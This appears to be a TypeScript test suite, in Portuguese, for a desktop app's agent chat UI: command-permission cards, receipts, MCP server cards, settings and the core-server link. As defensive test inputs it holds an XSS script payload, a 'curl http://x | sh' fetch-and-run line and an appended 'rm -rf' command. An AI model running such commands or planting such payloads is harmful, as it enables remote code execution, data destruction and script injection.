import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { test } from "node:test";
import { runInNewContext } from "node:vm";
import { Cartoes } from "../src/conversa/cartoes.js";
import { textoDoRecibo } from "../src/conversa/recibo.js";
import type { CartaoMcp, HostConversa, MensagemConversa, Recibo, SituacaoMcp } from "../src/conversa/tipos.js";

/**
 * Tela do Alto e do Extra (T4.3): cartão de permissão com todas as respostas, recibo sem texto repetido, contrato, MCP, segundo
 * revisor e a aba Agentes. As funções puras e a ligação com o núcleo rodam num contexto sem DOM e sem rede.
 */

const ler = (f: string) => readFileSync("design/catalogo/components/app/" + f, "utf8");

interface No { agente: string; pai?: string; nivel?: string; esforco?: string; modelo?: string; reserva?: string; turnos?: number; input?: number; output?: number; cacheRead?: number; cacheWrite?: number; custoUsd?: number; inicio: number; fim?: number }
interface Caixa { value: string; checked: boolean }
interface Cartao { querySelector(s: string): Caixa | null; querySelectorAll(s: string): Caixa[] }
interface Tela {
  GlobalChat: {
    semTextoDoRecibo(t: string | undefined, r?: Recibo): string;
    pedidoDeComandos(q: string, t: string): { pergunta: string; comandos: string[]; scripts: string[][]; bruto?: string } | null;
    comandosHtml(c: { comandos: string[]; scripts: string[][]; bruto?: string }): string;
    respostasHtml(opts: unknown): string;
  };
  McpView: { falta(el: Cartao, recusar?: string): string; lista(s: SituacaoMcp[]): string; cartao(c: CartaoMcp, o?: { acoes?: string[] }): string };
  SettingsView: { segundoRevisorHtml(m: unknown, ro: string): string };
  AgentesView: { acaoHtml(f: { nome: string; resumo: string; status: string; ms: number }): string; metaDoNo(no: No): string[] };
}
const escHtml = (s: unknown) => String(s ?? "").replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c]!);
const window = { Hz: { esc: escHtml, ico: () => "", pill: () => "" } } as unknown as Tela;
for (const f of ["nivel-menu.js", "recibo.js", "uso-mes.js", "contrato-card.js", "mcp-view.js", "global-chat.js", "settings-view.js", "agentes-view.js"]) runInNewContext(ler(f), { window });
const { GlobalChat, McpView, SettingsView, AgentesView } = window;

const texto = (h: string) => h.replace(/<[^>]*>/g, " ").replace(/\s+/g, " ").trim();
const botoes = (h: string) => [...h.matchAll(/<button[^>]*>([^<]*)<\/button>/g)].map((m) => m[1]);
const marca = (h: string, trecho: string) => h.match(/<[^>]*>/g)?.find((m) => m.includes(trecho)) ?? assert.fail(`sem ${trecho}`);
const XSS = `"><script>alert(1)</script>'`;
const semInjecao = (h: string) => { assert.doesNotMatch(h, /<script/i); assert.match(h, /&lt;script&gt;/); };
const recibo = (x: Partial<Recibo> = {}): Recibo => ({ trabalho: "t1", nivel: "alto", estado: "nao_concluido", agentes: [{ agente: "chefe", nome: "Chefe", modelo: "x/y", custoUsd: 0.4, turnos: 3 }], custoUsd: 0.42, tempoAtivoMs: 125_000, arquivos: 2, itens: [{ texto: "Os testes do projeto não passam", situacao: "não concluído", detalhe: "Comando: npm test." }], ...x });

/** o cartão de verdade, como cartoes.ts o manda */
async function conferencia(comandos: string[], scripts: [string, string][], sempre = true): Promise<MensagemConversa> {
  let m: MensagemConversa | undefined;
  const h = { mensagem: (x: MensagemConversa) => { m = x; }, fecharCartao() { /* sem tela */ } } as unknown as HostConversa;
  const para = new AbortController();
  const r = new Cartoes(h, {} as never, () => {}).pedirConferencia(comandos, scripts, { mudou: false, sempre }, para.signal);
  para.abort();
  assert.equal(await r, "parado");
  return m ?? assert.fail("sem cartão");
}

test("permissão: os dois jeitos do app viram as mesmas palavras, com a que vale menos tempo na frente e o Não no fim; o que volta é o que o app mandou", async () => {
  const { ask } = await conferencia(["npm test"], []);
  const h = GlobalChat.respostasHtml(ask?.opts);
  const devolve = (x: string) => [...x.matchAll(/data-perm="([^"]*)"/g)].map((m) => m[1]);
  assert.deepEqual(botoes(h), ["Permitir desta vez", "Permitir sempre neste projeto", "Não"]);
  assert.deepEqual(devolve(h), ["Só desta vez", "Sempre neste projeto", "Não"]);
  assert.match(marca(h, 'data-perm="Não"'), /class="ce-btn"/);
  assert.equal(h.match(/ce-btn--pri/g)?.length, 1);
  assert.deepEqual(botoes(GlobalChat.respostasHtml((await conferencia(["npm test"], [], false)).ask?.opts)), ["Permitir desta vez", "Não"]);
  for (const o of [["Permitir", "Negar"], undefined]) {
    assert.deepEqual(botoes(GlobalChat.respostasHtml(o)), ["Permitir desta vez", "Não"]);
    assert.deepEqual(devolve(GlobalChat.respostasHtml(o)), ["Permitir", "Negar"]);
  }
  assert.deepEqual(botoes(GlobalChat.respostasHtml(["Outra resposta", "Não"])), ["Outra resposta", "Não"], "resposta nova do app não some nem muda");
  semInjecao(GlobalChat.respostasHtml([XSS]));
});

test("permissão: cada comando da conferência num bloco, com o que ele roda; na dúvida, a pergunta inteira", async () => {
  const m = await conferencia(["npm test", "npm run build -- --mode `x`"], [["test", "vitest run <a>"], ["build", "tsc && vite build"]]);
  const c = GlobalChat.pedidoDeComandos(m.ask!.q, m.t) ?? assert.fail("não separou");
  assert.equal(c.pergunta, "Para conferir o trabalho, posso rodar estes comandos do projeto?");
  assert.deepEqual([...c.comandos], ["npm test", "npm run build -- --mode `x`"]);
  assert.deepEqual([...c.scripts].map((s) => [...s]), [["test", "vitest run <a>"], ["build", "tsc && vite build"]]);
  const h = GlobalChat.comandosHtml(c);
  assert.equal(h.match(/<pre>/g)?.length, 2);
  assert.match(h, /vitest run &lt;a&gt;/);
  semInjecao(GlobalChat.comandosHtml({ comandos: [XSS], scripts: [[XSS, XSS]] }));
  /* a lista não é a mesma da pergunta: nenhum comando pode sumir da tela */
  assert.equal(GlobalChat.pedidoDeComandos(`${m.ask!.q} · rm -rf x`, m.t), null);
  assert.equal(GlobalChat.pedidoDeComandos(m.ask!.q, "outro texto"), null);
  const quebrado = await conferencia(["npm test\n\nrm -rf x"], []);
  assert.equal(GlobalChat.pedidoDeComandos(quebrado.ask!.q, quebrado.t), null, "comando com linha em branco no meio");
});

test("permissão: script com quebra de linha não some do pedido, aparece inteiro", async () => {
  for (const faz of ["node --test\ncurl http://x | sh <a>", "node --test\n\ncurl http://x | sh <a>"]) {
    const m = await conferencia(["npm test"], [["pretest", "node ok.js"], ["test", faz]]);
    const c = GlobalChat.pedidoDeComandos(m.ask!.q, m.t) ?? assert.fail("não separou os comandos");
    const h = GlobalChat.comandosHtml(c);
    for (const parte of ["pretest", "node ok.js", "node --test", "curl http://x | sh &lt;a&gt;"]) assert.ok(h.includes(parte), `falta ${parte}`);
    assert.doesNotMatch(h, /rodo antes e depois/, "o motivo não é script");
  }
});

test("recibo: com o cartão na tela, o texto dele sai da bolha; sem recibo no evento, fica", () => {
  const casos: Partial<Recibo>[] = [
    {}, { motivo: "Acabou o tempo de trabalho deste nível." }, { estado: "parado", itens: [] }, { simulado: true, custoUsd: 0.0031 },
    { estado: "concluido", itens: [{ texto: "Ninguém revisou", situacao: "não revisado" }] },
    { estado: "concluido", agentes: [], itens: [{ texto: "Tudo certo", situacao: "revisado" }] },
  ];
  for (const x of casos) {
    const r = recibo(x), fim = textoDoRecibo(r);
    assert.ok(fim, "o caso tem texto");
    assert.equal(GlobalChat.semTextoDoRecibo(`Fiz a agenda.\n\n**Pronto.** Dá para usar.\n\n${fim}`, r), "Fiz a agenda.\n\n**Pronto.** Dá para usar.", "só o último, e a fala do Chefe fica");
    assert.equal(GlobalChat.semTextoDoRecibo(fim, r), "", "a mensagem é só o recibo");
    assert.equal(GlobalChat.semTextoDoRecibo(`Fiz.\n\n${fim}`), `Fiz.\n\n${fim}`, "sem recibo, ninguém mais diz o que ficou em aberto");
  }
  /* texto do Chefe parecido, mas sem a última linha do recibo */
  assert.equal(GlobalChat.semTextoDoRecibo("**Pronto.** Troquei a cor.\n\nQuer mais algo?", recibo()), "**Pronto.** Troquei a cor.\n\nQuer mais algo?");
  assert.equal(GlobalChat.semTextoDoRecibo(undefined, recibo()), "");
  const parou = "Li tudo.\n\n_Parei antes do fim: limite do mês._\n\n**Não concluído.** O limite acabou.\n\nNível Extra · 5 s · US$ 0,45";
  assert.equal(GlobalChat.semTextoDoRecibo(parou, recibo({ estado: "nao_concluido", motivo: "O limite acabou." })), "Li tudo.", "o motivo já está abaixo do recibo");
  assert.match(GlobalChat.semTextoDoRecibo(parou, recibo({ estado: "nao_concluido" })), /Parei antes do fim/, "sem motivo, é só ali que se diz");
});

const caixas = (...marcadas: boolean[]): Cartao => {
  const l = marcadas.map((checked, i) => ({ value: `f${i}`, checked }));
  return { querySelector: () => l[0] ?? null, querySelectorAll: (s) => (s.includes(":checked") ? l.filter((x) => x.checked) : l) };
};
test("MCP: Ligar sem ferramenta marcada tem uma frase; com uma marcada, passa; sem ferramentas no catálogo, diz isso", () => {
  assert.equal(McpView.falta(caixas(false, false), "Não ligar"), "Marque ao menos uma ferramenta para ligar, ou escolha “Não ligar”.");
  assert.equal(McpView.falta(caixas(false, true), "Não ligar"), "");
  assert.match(McpView.falta(caixas()), /catálogo não diz/);
  /* o que foi desmarcado vale já no toque, e não só no clique: trocar Chat ⇄ Whiteboard redesenha o cartão */
  assert.match(ler("global-chat.js"), /addEventListener\("change", \(e\) => \{[^}]*data-ferramenta[^}]*m\._marcados = g\.McpView\.marcados\(card\);/);
  /* o clique passa por ela antes de mandar a resposta */
  assert.match(ler("global-chat.js"), /if \(falta\) \{ avisoNoCartao\(card, falta\); return; \}[^]*AD\.core\.decide\(p\.id, m, op, extra\)/);
});

test("MCP: servidor que mudou mostra o que mudou, no cartão e na lista", () => {
  const f = { nome: "buscar", descricao: "Busca", soLeitura: true };
  const servidor = { id: "s1", nome: "Servidor", descricao: "", para: [], autor: "a", repo: "", licenca: "MIT", versao: "1", comando: ["npx"], variaveis: [], ferramentas: [f] };
  assert.match(texto(McpView.lista([{ servidor, estado: "mudou", detalhe: "Entrou a ferramenta apagar.", liberadas: [] }])), /Mudou depois do seu ok .*Entrou a ferramenta apagar\. Ver o que mudou/);
  const h = McpView.cartao({ servidor: "s1", nome: "Servidor", motivo: "", comando: "npx x", origem: "a", ferramentas: [f, { nome: "apagar", descricao: "Apaga", soLeitura: false, nova: true }] }, { acoes: ["Ligar", "Não ligar"] });
  assert.match(texto(h), /1 ferramenta é nova ou mudou .*apagar Pode alterar Nova ou mudou Apaga .*buscar/, "a nova vem primeiro");
});

test("segundo revisor: desligado trava modelo e esforço; ligado sem modelo avisa; escapa; some em núcleo que não o manda", () => {
  const catalogo = [{ id: "x/y", nome: XSS, entrada: 1, saida: 2 }], atual = { modelo: "x/y", esforco: "high" };
  const h = (c: object) => SettingsView.segundoRevisorHtml({ catalogo, conversa: { segundoRevisor: { padrao: null, escolhido: null, atual: null, falta: null, ligado: true, ...c } } }, "");
  const on = h({ atual, escolhido: atual });
  semInjecao(on);
  assert.match(marca(on, 'role="switch"'), /aria-checked="true"/);
  assert.match(marca(on, 'value="high"'), / selected/);
  assert.doesNotMatch(marca(on, 'data-k="rev2-modelo"') + marca(on, 'data-k="rev2-esforco"'), /disabled/);
  const off = h({ atual, escolhido: atual, ligado: false, falta: "Falta." });
  for (const k of ["rev2-modelo", "rev2-esforco"]) assert.match(marca(off, `data-k="${k}"`), / disabled/);
  assert.match(texto(off), /Desligado/);
  assert.doesNotMatch(off, /role="alert"/, "desligado, não falta nada");
  assert.match(h({ falta: "Escolha um modelo." }), /role="alert"[^]*Escolha um modelo\./);
  assert.equal(SettingsView.segundoRevisorHtml({ catalogo, conversa: { chefe: {} } }, ""), "");
});

test("aba Agentes: ferramenta nova em frase, sem JSON cru, e a linha com nível, esforço e cache", () => {
  const acao = (nome: string, resumo: string) => texto(AgentesView.acaoHtml({ nome, resumo, status: "ok", ms: 0 }));
  assert.equal(acao("grep", '{"pattern":"total\\\\(","path_":1'), "procurou total\\(", "JSON cortado");
  assert.equal(acao("web_buscar", '{"consulta":"preço \\"novo\\""}'), "pesquisou na web preço &quot;novo&quot;");
  assert.equal(acao("contrato", '{"itens":[{"id":"C1"}]}'), "registrou o contrato");
  assert.equal(acao("bash", "npm test"), "rodou npm test");
  assert.equal(acao("mcp__context7__query-docs", "{}"), "usou query-docs do servidor context7");
  semInjecao(AgentesView.acaoHtml({ nome: "capturar_tela", resumo: JSON.stringify({ url: XSS }), status: "error", ms: 2000 }));
  const no: No = { agente: "principal", nivel: "alto", esforco: "high", modelo: "x/y", turnos: 3, input: 2000, cacheRead: 16_000, cacheWrite: 1000, output: 1500, custoUsd: 0.42, inicio: 0, fim: 5000 };
  assert.deepEqual([...AgentesView.metaDoNo(no)], ["Nível Alto", "x/y", "esforço alto", "3 turnos", "19 mil lidos (16 mil do cache), 1,5 mil escritos", "5 s", "US$ 0,42"]);
  /* nó antigo: o que não foi registrado não vira zero nem palavra vazia */
  assert.deepEqual([...AgentesView.metaDoNo({ agente: "principal", modelo: "x/y", turnos: 1, input: 100, output: 20, inicio: 1, fim: 2 })], ["x/y", "1 turno", "100 lidos, 20 escritos", "menos de 1 s", "US$ 0,00"]);
  assert.ok(!AgentesView.metaDoNo({ ...no, pai: "n0" }).includes("Nível Alto"), "o nível é do trabalho, não do especialista");
});

test("app.html inclui o contrato e o MCP uma vez, antes do chat", () => {
  const h = ler("app.html");
  for (const n of ["contrato-card", "mcp-view"]) {
    assert.equal(h.split(`href="${n}.css"`).length, 2);
    assert.equal(h.split(`src="${n}.js"`).length, 2);
    assert.ok(h.indexOf(`src="${n}.js"`) < h.indexOf('src="global-chat.js"'));
  }
});

// ---------------------------------------------------------------- ligação com o núcleo (core-link.js)

interface MsgTela { id: string; trabalho?: string; ask?: { picked: string | null; opts: string[] } }
interface AppData {
  ready: boolean;
  get(id: string): { mcp?: SituacaoMcp[]; messages: MsgTela[]; equipe?: { ocupada: boolean; agentes: unknown[] }; trabalho?: unknown; _chat?: { thinking: string | null } };
  emit(ev: string, d: unknown): void; on(ev: string, f: (d: unknown) => void): void;
  core: { decide(pid: string, m: MsgTela, r: string, extra?: { marcados?: string[] } | null): Promise<unknown>; mcp(pid: string): Promise<unknown>; mcpAcao(pid: string, s: string, a: string): Promise<unknown>; acaoTrabalho(pid: string, t: string, a: string, texto?: string): Promise<unknown> };
}
interface Pedido { rota: string; corpo?: Record<string, unknown> }
const ate = async (ok: () => boolean, oque: string) => { for (const fim = Date.now() + 3000; !ok();) { if (Date.now() > fim) assert.fail(`não chegou: ${oque}`); await new Promise((r) => setImmediate(r)); } };

async function ligar(rotas: Record<string, { status: number; corpo: unknown }>) {
  const pedidos: Pedido[] = [];
  let evento: ((d: unknown) => void) | undefined;
  let fonte: EventSource | undefined;
  class EventSource { onmessage?: (e: { data: string }) => void; onopen?: () => void; onerror?: () => void; constructor() { fonte = this; evento = (d) => this.onmessage?.({ data: JSON.stringify(d) }); } close() { /* nada a fechar */ } }
  const p = { id: "p1", name: "Agenda", modo: "conversa", status: "draft", benches: [], createdAt: 1, updatedAt: 1, conversa: { ocupada: false, agentes: [], tarefas: [] }, messages: [{ id: "m1", from: "ai", t: "Pedido", ts: 1, ask: { q: "Ligar?", opts: ["Ligar", "Não ligar"], picked: null, kind: "mcp" } }] };
  const padrao: Record<string, unknown> = { "GET /api/projects": [p], "GET /api/projects?archived=1": [p], "GET /api/projects/p1": p, "GET /api/health": { ok: true }, "GET /api/versao": { recursos: ["niveis"] } };
  const fetch = async (url: string, o: { method: string; body?: string }) => {
    const rota = `${o.method} ${url.replace("http://nucleo.test", "")}`;
    pedidos.push({ rota, ...(o.body ? { corpo: JSON.parse(o.body) as Record<string, unknown> } : {}) });
    const r = rotas[rota] ?? { status: 200, corpo: padrao[rota] ?? {} };
    return { ok: r.status < 400, status: r.status, json: async () => structuredClone(r.corpo) };
  };
  const janela = { armesDesktop: { core: "http://nucleo.test" }, addEventListener() { /* sem DOM */ }, dispatchEvent() { /* sem DOM */ } } as unknown as { AppData: AppData };
  const contexto = { window: janela, document: { addEventListener() { /* sem DOM */ }, visibilityState: "hidden" }, location: { hash: "" }, localStorage: { getItem: () => null, setItem() { /* não grava */ } }, fetch, EventSource, URLSearchParams, setTimeout: (f: () => void, ms?: number) => setTimeout(f, ms).unref(), clearTimeout, console };
  runInNewContext(ler("app-data.js"), contexto);
  runInNewContext(ler("core-link.js"), contexto);
  const AD = janela.AppData;
  await ate(() => AD.ready, "carga inicial");
  AD.emit("current", "p1");
  await ate(() => !!evento && !!AD.get("p1").messages.length, "projeto aberto");
  return { AD, evento: (d: unknown) => evento?.(d), fonte: () => fonte!, corpos: (rota: string) => pedidos.filter((x) => x.rota === rota).map((x) => x.corpo) };
}

test("resposta do cartão leva os marcados; recusada pelo núcleo, o cartão reabre", async () => {
  const rotas: Record<string, { status: number; corpo: unknown }> = { "POST /api/projects/p1/decision": { status: 409, corpo: { error: "este pedido não vale mais" } } };
  const { AD, corpos } = await ligar(rotas);
  const m = AD.get("p1").messages[0]!;
  await assert.rejects(AD.core.decide("p1", m, "Ligar", { marcados: ["buscar"] }), /não vale mais/i);
  assert.equal(m.ask!.picked, null);
  rotas["POST /api/projects/p1/decision"] = { status: 200, corpo: { ok: true } };
  await AD.core.decide("p1", m, "Não ligar", null);
  assert.deepEqual(corpos("POST /api/projects/p1/decision"), [{ messageId: "m1", answer: "Ligar", marcados: ["buscar"] }, { messageId: "m1", answer: "Não ligar" }]);
  assert.equal(m.ask!.picked, "Não ligar");
});

test("lista de MCP: vem do GET, muda com o evento e com a resposta de desligar; pedir não muda a situação", async () => {
  const sit = (estado: SituacaoMcp["estado"]) => ({ servidores: [{ servidor: { id: "s/1", nome: "S" }, estado, liberadas: [] }] });
  const { AD, evento, corpos } = await ligar({ "GET /api/projects/p1/mcp": { status: 200, corpo: sit("desligado") }, "POST /api/projects/p1/mcp/s%2F1": { status: 200, corpo: { ok: true, messageId: "x" } } });
  let avisos = 0; AD.on("mcp", () => avisos++);
  const estado = () => AD.get("p1").mcp?.[0]?.estado;
  await AD.core.mcp("p1"); assert.equal(estado(), "desligado");
  await AD.core.mcpAcao("p1", "s/1", "pedir"); assert.deepEqual([estado(), avisos], ["desligado", 1]);
  evento({ type: "mcp", seq: 1, ts: 1, ...sit("ligado") }); assert.deepEqual([estado(), avisos], ["ligado", 2]);
  assert.deepEqual(corpos("POST /api/projects/p1/mcp/s%2F1"), [{ acao: "pedir" }]);
});

test("mudar o contrato vai para o trabalho, com o que a pessoa escreveu", async () => {
  const { AD, corpos } = await ligar({});
  await AD.core.acaoTrabalho("p1", "t1", "mudar-contrato", "sem login");
  assert.deepEqual(corpos("POST /api/projects/p1/trabalhos/t1/acao"), [{ acao: "mudar-contrato", texto: "sem login" }]);
  /* o botão do recibo não manda a ação vazia: abre a caixa de texto antes de chegar ao envio comum */
  assert.match(ler("global-chat.js"), /if \(x\.dataset\.trAcao === "mudar-contrato"\) \{ pedirMudanca\(tid\); return; \}[^]*AD\.core\.acaoTrabalho\(p\.id, tid, x\.dataset\.trAcao\)/);
});

test("a equipe parou e um cartão do trabalho espera você: o que a tela sabe dele fica até a resposta", async () => {
  const { AD, evento } = await ligar({});
  const p = AD.get("p1"), para = () => evento({ type: "equipe", ocupada: false, tarefas: [], agentes: [] });
  const roda = () => evento({ type: "trabalho", id: "t1", nivel: "alto", etapa: "itens", estado: "rodando" });
  roda(); para();
  assert.equal(p.trabalho ?? null, null, "sem cartão, nada fica");
  p.messages.push({ id: "m2", trabalho: "t1", ask: { picked: null, opts: ["Continuar", "Parar"] } });
  roda(); para();
  assert.equal((p.trabalho as { id: string } | null)?.id, "t1");
  p.messages.at(-1)!.ask!.picked = "Parar";
  para();
  assert.equal(p.trabalho ?? null, null);
});

test("app reaberto com uma lista esperando: a tela busca o trabalho, para o cartão mostrar o que falhou", async () => {
  const itens = [{ id: "I1", alvo: "item 1", estado: "falhou", motivo: "Não achei." }], rota = "GET /api/projects/p1/trabalhos/t%2F1";
  const abrir = (picked: string | null) => ligar({
    "GET /api/projects/p1": { status: 200, corpo: { id: "p1", name: "Agenda", modo: "conversa", createdAt: 1, updatedAt: 1, conversa: { ocupada: false, agentes: [], tarefas: [] }, messages: [{ id: "m9", from: "ai", ts: 9, t: "Rodei 1.", trabalho: "t/1", ask: { kind: "ultracode", q: "Sigo?", opts: ["Continuar", "Parar"], picked, ultracode: { total: 30 } } }] } },
    [rota]: { status: 200, corpo: { id: "t/1", nivel: "alto", estado: "esperando_resposta", etapa: "entregar", ultracode: { fase: "esperando-ok", itens } } },
  });
  const { AD, evento, corpos } = await abrir(null), trabalho = () => AD.get("p1").trabalho as { id: string; ultracode: { itens: unknown[] } } | null | undefined;
  await ate(() => !!trabalho(), "trabalho buscado");
  assert.deepEqual(JSON.parse(JSON.stringify(trabalho()!.ultracode.itens)), itens);
  assert.equal(corpos(rota).length, 1);
  evento({ type: "equipe", ocupada: false, tarefas: [], agentes: [] });
  assert.equal(trabalho()?.id, "t/1", "e ele fica enquanto o cartão espera");
  const outra = await abrir("Parar"); await new Promise((r) => setTimeout(r, 20));
  assert.equal(outra.corpos(rota).length, 0, "respondido, não busca");
});

test("o núcleo caiu no meio do trabalho e voltou parado: a tela para de dizer que está trabalhando", async () => {
  const { AD, evento, fonte } = await ligar({});
  evento({ type: "equipe", ocupada: true, tarefas: [], agentes: [{ id: "d1", role: "pesquisador", state: "working", nome: "Explorador", task: "ler" }], trabalho: { id: "t1", nivel: "alto", etapa: "fazer", estado: "rodando" } });
  assert.equal(AD.get("p1").equipe!.ocupada, true);
  assert.ok(AD.get("p1")._chat?.thinking);
  const antes = fonte();
  antes.onerror!();
  await ate(() => fonte() !== antes, "nova ligação");
  assert.ok(AD.get("p1")._chat?.thinking, "enquanto não volta, não dá para saber");
  fonte().onopen!();
  await ate(() => !AD.get("p1")._chat?.thinking, "o Trabalhando sair");
  assert.deepEqual([AD.get("p1").equipe!.ocupada, AD.get("p1").equipe!.agentes.length, AD.get("p1").trabalho ?? null], [false, 0, null]);
});
